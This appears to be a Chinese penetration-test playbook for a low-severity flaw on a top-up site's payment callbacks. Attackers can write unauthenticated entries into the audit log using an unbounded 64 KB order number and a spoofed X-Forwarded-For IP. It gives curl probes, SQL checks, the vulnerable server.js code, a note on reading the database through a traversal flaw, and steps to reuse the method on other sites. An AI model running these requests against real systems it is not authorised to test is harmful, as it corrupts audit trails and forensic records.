# 支付回跳/回调端点未鉴权审计日志注入（out_trade_no 无界长度 + XFF 伪造审计 ip）

## 适用与前置条件
- 目标形态：nginx + Node.js/Express 自研代充/发卡站，支付回跳 `/api/payments/return`、异步回调 `/api/payments/notify`，审计落 `audit_logs`。
- 零凭据：无需账号、Cookie、Token，也**不需要支付商户密钥** —— 审计写入发生在验签之前。
- 信道：必须直连 `curl -sk --noproxy '*'`（平台 mitm 代理会截断/改写 body，制造 502/000 假阴性）。
- 必须有一条**落库核验通道**，任选其一：
  1. 同任务静态目录穿越面只读拉取 `data/gptplus.db` + `data/gptplus.db-wal`（本环境用此，离线重放，只读不改目标）；
  2. 后台会话 `GET /api/admin/audit` 分页读 audit_logs（需管理员登录）；
  3. 都没有时只能做「响应差异 + 行数增长」的间接判据，**不足以证明落库，结论要降级**。

## Step 0 路由存在性三态对照（先做，防打错前缀）
```bash
H=https://<host>
# 期望：303 + Location: /payment-result.html?out_trade_no=<probe>&payment_error=verify
curl -sS -k --noproxy '*' -D - -o /dev/null "$H/api/payments/return?out_trade_no=ZZQ_PROBE_<rand>"
# 对照：未知 /api 路由 → 404 + SPA 首页；非本前缀 → nginx 405/SPA 首页
curl -sS -k --noproxy '*' -D - -o /dev/null "$H/api/zz_rand_<rand>"
```
- GET 只触发「验签失败」分支，是最轻的探针。
- POST 带 `trade_status=TRADE_SUCCESS` 且无 `sign` 时，网关可能回 502（body 数百字节）——**这不代表没写库**，见 Step 1。

## Step 1 单条大 payload 证明长度无上限
用文件承载 body，避免 shell 参数长度限制：
```bash
python3 - <<'PY'
open('/tmp/big_body.txt','w').write('out_trade_no=' + 'Q'*65536 + '&trade_status=TRADE_SUCCESS')
PY
curl -sS -k --noproxy '*' -X POST "$H/api/payments/return" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary @/tmp/big_body.txt -D hdr.txt -o resp.bin \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n'
```
判据（**只看库，不看状态码**）：
```sql
SELECT id, action, length(detail), ip, created_at
FROM audit_logs WHERE action='payment.return_rejected' ORDER BY id DESC LIMIT 5;
```
- 命中：新增一行 `action=payment.return_rejected`，`length(detail)` ≈ 65536 + JSON 包装开销（实测 65581），远超正常订单号的几十字节。
- `detail` 形如 `{"orderNo":"QQQ…","reason":"signature_or_status"}`，证明 `out_trade_no` 原样无截断落库。

## Step 2 X-Forwarded-For 直落审计 ip
```bash
curl -sS -k --noproxy '*' -D - -o /dev/null \
  "$H/api/payments/return?out_trade_no=ZZQ_AUDIT_PROBE_82306" \
  -H 'X-Forwarded-For: ZZQAUDITPROBE'
```
判据：
- 响应 303 → `Location: /payment-result.html?out_trade_no=ZZQ_AUDIT_PROBE_82306&payment_error=verify`；
- `audit_logs` 对应新行 `ip='ZZQAUDITPROBE'`（字面值，不校验 IP 语法）。
- 再发一发 `X-Forwarded-For: 1.1.1.1, 2.2.2.2`，若落库为 `1.1.1.1` 即证明取 `split(',')[0].trim()` 首值 —— 溯源可被完全指定。

## Step 3 存储面量化（证明「无界」不是理论）
```sql
SELECT count(*) AS n, sum(length(detail)) AS bytes, max(length(detail)) AS mx FROM audit_logs;
```
实测：`n=627 / 35332B → n=969 / 156303B`，`max(length(detail))=65581`。
注意：总量含并发/他人流量，定位自己那几行时用唯一 orderNo 前缀（如 `ZZQ_AUDIT_PROBE_<rand>`）过滤，不要拿总量差当单请求证据。

## 白盒依据（server.js）
```js
function audit(action, detail, meta = {}) {
  db.prepare('INSERT INTO audit_logs(action,detail,created_at,actor,ip) VALUES(?,?,?,?,?)')
    .run(action, JSON.stringify(detail), now(), meta.actor || 'system', meta.ip || '');
}
function clientIp(req) {
  return String(req.headers['x-forwarded-for'] || req.socket.remoteAddress || '')
    .split(',')[0].trim();
}
```
- `detail` 无 length 截断；
- `clientIp()` 无条件信任 `X-Forwarded-For` 首值，无可信代理白名单。

## 影响边界（必须如实写进报告）
- 后台消费侧已做 HTML 转义：`/api/admin/audit` 的 `renderLogs` 先 `esc(detailText(item.detail))` 再插入 innerHTML，因此**不构成页面脚本注入**。
- 真实影响仅两条：
  1. 未鉴权写入审计噪声：可伪造任意 `orderNo` 与任意来源 IP，污染事后溯源、对账与风控排查；
  2. 单条无上限且可重复 → 库文件 + WAL 膨胀（存储面消耗）。
- 该缺陷不可用于获得更高权限，也不能直接读写订单、兑换凭证或资金。定级 low。

## 失败时的常见原因（按命中率排序）
1. **拿响应码判定**：502 / 303 都不代表写没写。502 只是网关 body 超限或上游超时的表现，应用侧 `audit()` 已提交。必须以 `audit_logs` 行或后台审计接口回读为准。
2. **反代覆盖了 XFF**：若 nginx 配了 `proxy_set_header X-Forwarded-For $remote_addr`，落库的是真实出口 IP，本点不成立。用两个不同 XFF 值各打一发，看 `ip` 是否随之变化即可判定。
3. **路由前缀打错**：`/api/payments/return` 只挂在真实 API 前缀；打主站前端路径会回 SPA 首页/404，别误判为「端点不存在」。
4. **网关 body 限制**：极大 body 可能被 `client_max_body_size` 直接 413。此时按 4KB / 64KB / 256KB 梯度找「能进应用且足以证明无上限」的最大值；单纯 413 不能证明应用侧有上限（那是网关的，不是应用的）。
5. **detail 结构变了**：字段名或 action 改名时按 `action LIKE 'payment.%rejected%'` 找行；若 detail 为空串，说明该版本改成了别的审计结构，需重新读 server.js。

## 换目标复用
同类自研代充/发卡站的 `/api/payments/{return,notify}`、`/api/pay/notify`、`/api/orders/callback`、`/api/checkout/notify` 常见「先审计后验签」。打法固定四步：GET 三态确认路由 → 单发大 `orderNo` → 单发自定义 `X-Forwarded-For` → 用后台审计接口或数据库只读通道核验 `length(detail)` 与 `ip`。全程只需 3–5 发请求，不做批量刷写、不做 DoS。